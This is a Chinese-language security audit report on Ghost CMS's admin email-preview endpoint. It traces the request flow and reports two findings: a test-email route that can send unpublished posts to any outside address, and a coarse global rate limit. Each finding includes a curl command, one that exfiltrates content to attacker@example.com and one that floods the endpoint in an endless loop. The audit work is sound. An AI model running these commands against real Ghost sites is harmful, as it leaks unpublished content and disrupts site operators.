# 接口审计报告

## 1. 审计入口
- 审计函数：`api.email_previews.sendTestEmail`
- 路由/URL：`POST /ghost/api/admin/email_previews/posts/:id`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js:353`
- 认证要求：`shared.middleware.brute.previewEmailLimiter` + `mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| Path | `id` | `frame.options.id` | post id | 是 | 目标文章 ID |
| JSON Body | `emails` | `frame.data.emails` | string[] | 是 | 最多 1 个测试收件人 |
| JSON Body | `memberSegment` | `frame.data.memberSegment` | string | 是 | 模拟发送分组 |
| JSON Body | `newsletter` | `frame.data.newsletter` | slug | 是 | 指定 newsletter |
| Header | `Authorization` / Cookie | Header | token/session | 是 | 后台认证 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):353 注册为 `POST /ghost/api/admin/email_previews/posts/:id`。
2. 路由先经过 [ghost/core/core/server/web/shared/middleware/brute.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/shared/middleware/brute.js):150 的 `previewEmailLimiter`：
   - `ignoreIP: true`
   - key 固定为 `preview_email_blocked`
   - 属于全局共享限速，而不是按用户/文章/邮箱区分
3. endpoint 位于 [ghost/core/core/server/api/endpoints/email-previews.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/email-previews.js):27，调用 `emailService.controller.sendTestEmail(frame)`。
4. controller 位于 [ghost/core/core/server/services/email-service/email-controller.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/email-service/email-controller.js):55：
   - `_getFrameData(frame)` 取出 `status:'all'` 的 post
   - 读取 `frame.data.emails`
   - 为空则报错
   - 若数量 > 1 则报错
   - 调用 `service.sendTestEmail(post, newsletter, segment, emails)`
5. service 位于 [ghost/core/core/server/services/email-service/email-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/email-service/email-service.js):312：
   - 对每个 email 调用 `getExampleMember(email, segment)`
   - 调用 `#sendingService.send({... members, emailId:null}, {clickTrackingEnabled:false, openTrackingEnabled:false, isTestEmail:true})`
6. 该接口会把未发布文章渲染成真实邮件，并发送到调用方指定的单个邮箱地址。

## 4. 漏洞列表

### 漏洞 1: 测试邮件接口可向任意单个外部邮箱发送未发布内容，凭证泄露后可用于静默外传
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口允许后台调用方指定任意一个收件人邮箱，并把目标文章渲染后的测试邮件真正发出。由于 `_getFrameData()` 支持 `status:'all'`，攻击者只需拿到后台 token，就可以把尚未发布的邮件内容定向发送到自己的邮箱，实现低噪声的数据外传。
- 漏洞触发数据流：
  `POST /ghost/api/admin/email_previews/posts/:id`
  -> `previewEmailLimiter`
  -> `api.email_previews.sendTestEmail`
  -> `emailController._getFrameData(status:'all')`
  -> `emailService.sendTestEmail`
  -> `#sendingService.send(... isTestEmail:true)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/email_previews/posts/POST_ID HTTP/1.1
Host: target
Authorization: Ghost ADMIN_TOKEN
Content-Type: application/json

{
  "emails": ["attacker@example.com"]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/email_previews/posts/POST_ID' \
  -X POST \
  -H 'Authorization: Ghost REDACTED' \
  -H 'Content-Type: application/json' \
  --data '{"emails":["attacker@example.com"]}'
```
- 影响：
  可把内部营销内容、草稿邮件和链接静默发往攻击者控制邮箱，是现实的数据外传能力。
- 利用前提：
  需要后台权限。
- 现有防护：
  单次最多 1 个邮箱，全局 previewEmail 限速。
- 修复建议：
  限制测试邮件仅能发送到当前管理员邮箱或站点 allowlist 域；对该操作增加更细粒度审计。

### 漏洞 2: 预览邮件限速 key 固定且 `ignoreIP:true`，存在全局阻断/骚扰面
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  `previewEmailLimiter` 使用固定 key `preview_email_blocked`，且忽略 IP。结果是所有管理员、所有文章、所有测试邮件请求共享同一桶。攻击者若已拿到任一后台凭证，可以通过频繁调用该接口把全局测试邮件能力打满，影响其他管理员的正常运营操作。
- 漏洞触发数据流：
  `POST /ghost/api/admin/email_previews/posts/:id`
  -> `shared.middleware.brute.previewEmailLimiter`
  -> key 固定 `preview_email_blocked`
  -> 全站共享配额
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/email_previews/posts/POST_ID HTTP/1.1
Host: target
Authorization: Ghost ADMIN_TOKEN
Content-Type: application/json

{
  "emails": ["a@example.com"]
}
```
- 漏洞利用脚本或命令行：
```bash
while true; do
  curl -s 'https://target/ghost/api/admin/email_previews/posts/POST_ID' \
    -X POST \
    -H 'Authorization: Ghost REDACTED' \
    -H 'Content-Type: application/json' \
    --data '{"emails":["a@example.com"]}' >/dev/null
done
```
- 影响：
  可造成后台运营测试邮件功能被整体限流，属于低成本可用性打击面。
- 利用前提：
  需要后台权限。
- 现有防护：
  全局限流本身是防护，但粒度过粗。

## 5. 待验证点
- `sendingService.send()` 对测试邮件是否还会做发件域、收件域或发送速率限制。
- 哪些后台角色能调用测试邮件接口。
- 测试邮件模板中是否会包含可点击的内部预发布链接或其他敏感 token。

## 6. 结论
该接口是本批次里风险较高的一个。它把“未发布内容读取”升级成了“真实外发能力”。当前单邮箱限制并不能消除数据外传风险，反而更利于低噪声滥用。
